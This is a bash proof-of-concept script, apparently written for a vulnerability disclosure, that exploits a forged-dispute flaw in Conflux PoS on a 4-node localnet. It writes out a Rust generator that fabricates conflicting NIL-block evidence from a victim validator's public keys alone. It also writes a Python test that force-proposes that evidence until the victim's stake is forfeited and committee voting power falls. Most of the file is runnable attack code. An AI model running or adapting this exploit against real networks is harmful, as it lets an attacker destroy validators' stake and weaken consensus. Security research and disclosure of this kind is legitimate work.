#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet PoC demonstrating end-to-end exploit with before/after state
# ============================================================================
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " 4-node localnet PoC with end-to-end impact demonstration"
echo "=================================================================="
echo ""

# ============================================================================
# Step 1: Check toolchain
# ============================================================================
echo "[1/6] Checking toolchain..."
if ! command -v cargo >/dev/null 2>&1; then
    echo "ERROR: cargo not found. Install Rust: https://rustup.rs"
    exit 1
fi
if ! command -v python3 >/dev/null 2>&1; then
    echo "ERROR: python3 not found"
    exit 1
fi
echo "    cargo: $(cargo --version)"
echo "    python: $(python3 --version)"
echo ""

# ============================================================================
# Step 2: Build conflux binary
# ============================================================================
echo "[2/6] Building conflux binary..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -5
# Fix symlink issue: remove existing target dir before linking
rm -rf "$ROOT_DIR/target"
ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
echo "    Build complete"
echo ""

# ============================================================================
# Step 3: Setup Python environment
# ============================================================================
echo "[3/6] Setting up Python environment..."
if [ ! -d .venv ]; then
    if command -v uv >/dev/null 2>&1; then
        uv venv --python 3.11 --allow-existing
    else
        python3 -m venv .venv
    fi
fi
source .venv/bin/activate
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null 2>&1; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi
echo "    Python environment ready"
echo ""

# ============================================================================
# Step 4: Create Rust helper for JSON payload generation
# ============================================================================
echo "[4/6] Creating Rust helper for JSON payload generation..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"

cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Generate forged NIL block dispute payload for PoC
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(
        epoch, 0,
        HashValue::new([tag; 32]),
        HashValue::zero(),
        0, 0, None, None,
    );
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() != 5 {
        eprintln!("Usage: {} <bls_pub_key_hex> <vrf_pub_key_hex> <epoch> <round>", args[0]);
        std::process::exit(1);
    }
    
    let bls_hex = args[1].trim_start_matches("0x");
    let vrf_hex = args[2].trim_start_matches("0x");
    let epoch: u64 = args[3].parse().expect("invalid epoch");
    let round: u64 = args[4].parse().expect("invalid round");
    
    let bls_pk = ConsensusPublicKey::from_encoded_string(bls_hex).expect("invalid bls key format");
    let vrf_pk = ConsensusVRFPublicKey::from_encoded_string(vrf_hex).expect("invalid vrf key format");
    
    // Compute the correct 32-byte PoS address
    let node_id = NodeID::new(bls_pk.clone(), vrf_pk.clone());
    let addr = node_id.addr;
    
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr,
        bls_pub_key: bls_pk,
        vrf_pub_key: vrf_pk,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).expect("bcs encode na"),
            bcs::to_bytes(&nb).expect("bcs encode nb"),
        )),
    });
    
    // Output as JSON so Python can pass it directly to the RPC
    let addr_json = serde_json::to_value(&addr).unwrap();
    let payload_json = serde_json::to_value(&payload).unwrap();
    
    println!(r#"{{"address": {}, "payload": {}}}"#, addr_json, payload_json);
}
RUST_EOF

echo "    Building dispute_payload_gen..."
cd "$ROOT_DIR/tools/dispute_payload_gen"
cargo build --release 2>&1 | tail -3
cd "$ROOT_DIR"
echo "    Helper built successfully"
echo ""

# ============================================================================
# Step 5: Create Python PoC test
# ============================================================================
echo "[5/6] Creating Python PoC test..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PYTHON_EOF'
"""
LOCALNET PoC - Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1).
"""
import os, json, subprocess, time, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()          # default config => CIP-173 inert

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls_hex, vrf_hex, epoch, round_num):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls_hex, vrf_hex, str(epoch), str(round_num)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    print("\n" + "=" * 80 + "\nFINDING 1: Forged-Dispute Stake Forfeiture\n" + "=" * 80)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    v = infos[0]
    epoch = int(client.pos_status()["epoch"], 0)
    g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
    victim_addr, payload = g["address"], g["payload"]

    def avail():
        return int(client.pos_get_account(victim_addr)["status"]["availableVotes"], 0)

    print("\n" + "=" * 80 + "\nBEFORE EXPLOIT\n" + "=" * 80)
    b = client.pos_get_account(victim_addr)["status"]
    print(f"victim PoS address: {victim_addr}")
    print(f"  available={int(b['availableVotes'],0)} locked={int(b['locked'],0)} "
          f"unlocked={int(b['unlocked'],0)} forfeited={int(b['forfeited'],0)}")
    cb = node0.pos_getCommittee()["currentCommittee"]
    power_before = int(cb["totalVotingPower"], 0)
    print(f"  committee members={len(cb['nodes'])} total_power={power_before}")
    assert avail() > 0

    print("\n" + "=" * 80 + "\nATTACK - voting stays ON; race force_propose each round\n" + "=" * 80)
    print("  evidence: 2 fabricated NIL blocks, round-0 QCs, victim PUBLIC keys only")

    landed = False
    for attempt in range(60):
        blocks = sorted(client.pos_get_consensus_blocks(),
                        key=lambda x: int(x["round"], 16), reverse=True)
        # two highest blocks as parent candidates: one carries the HQC,
        # the other may still be an uncertified candidate
        for p in blocks[:2]:
            parent, pr = p["hash"], int(p["round"], 16)
            for n in nodes:
                try:
                    n.test_posForcePropose(hex(pr + 1), parent, [payload])
                except Exception:
                    pass          # node not the eligible VRF proposer this round
        client.generate_empty_blocks(3)
        if avail() == 0:
            print(f"  dispute committed after attempt {attempt + 1}")
            landed = True
            break
        time.sleep(0.2)

    assert landed, "dispute never committed - inspect node0/pos.log"

    print("\n" + "=" * 80 + "\nAFTER EXPLOIT\n" + "=" * 80)
    a = client.pos_get_account(victim_addr)["status"]
    print(f"  available={int(a['availableVotes'],0)} forfeited={int(a['forfeited'],0)} "
          f"unlocked={int(a['unlocked'],0)}")
    assert int(a["availableVotes"], 0) == 0

    print("\n" + "=" * 80 + "\nIMPACT - committee at next term\n" + "=" * 80)
    client.generate_empty_blocks(120); time.sleep(5)
    ca = node0.pos_getCommittee()["currentCommittee"]
    power_after = int(ca["totalVotingPower"], 0)
    print(f"  committee total_power {power_before} -> {power_after}")
    assert power_after < power_before
    print("\nRESULT: VULNERABILITY CONFIRMED on a 4-node network\n")
    
PYTHON_EOF

echo "    Python test created"
echo ""

# ============================================================================
# Step 6: Run the PoC
# ============================================================================
echo "[6/6] Running PoC on 4-node localnet..."
echo ""
echo "This will:"
echo "  1. Start 4-node PoS network"
echo "  2. Read initial state (BEFORE)"
echo "  3. Inject forged dispute transaction"
echo "  4. Read final state (AFTER)"
echo "  5. Demonstrate impact (stake forfeiture)"
echo ""
echo "Press Enter to continue or Ctrl+C to abort..."
read

export ROOT_DIR="$ROOT_DIR"
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" --tb=short

echo ""
echo "=================================================================="
echo " PoC Complete"
echo "=================================================================="
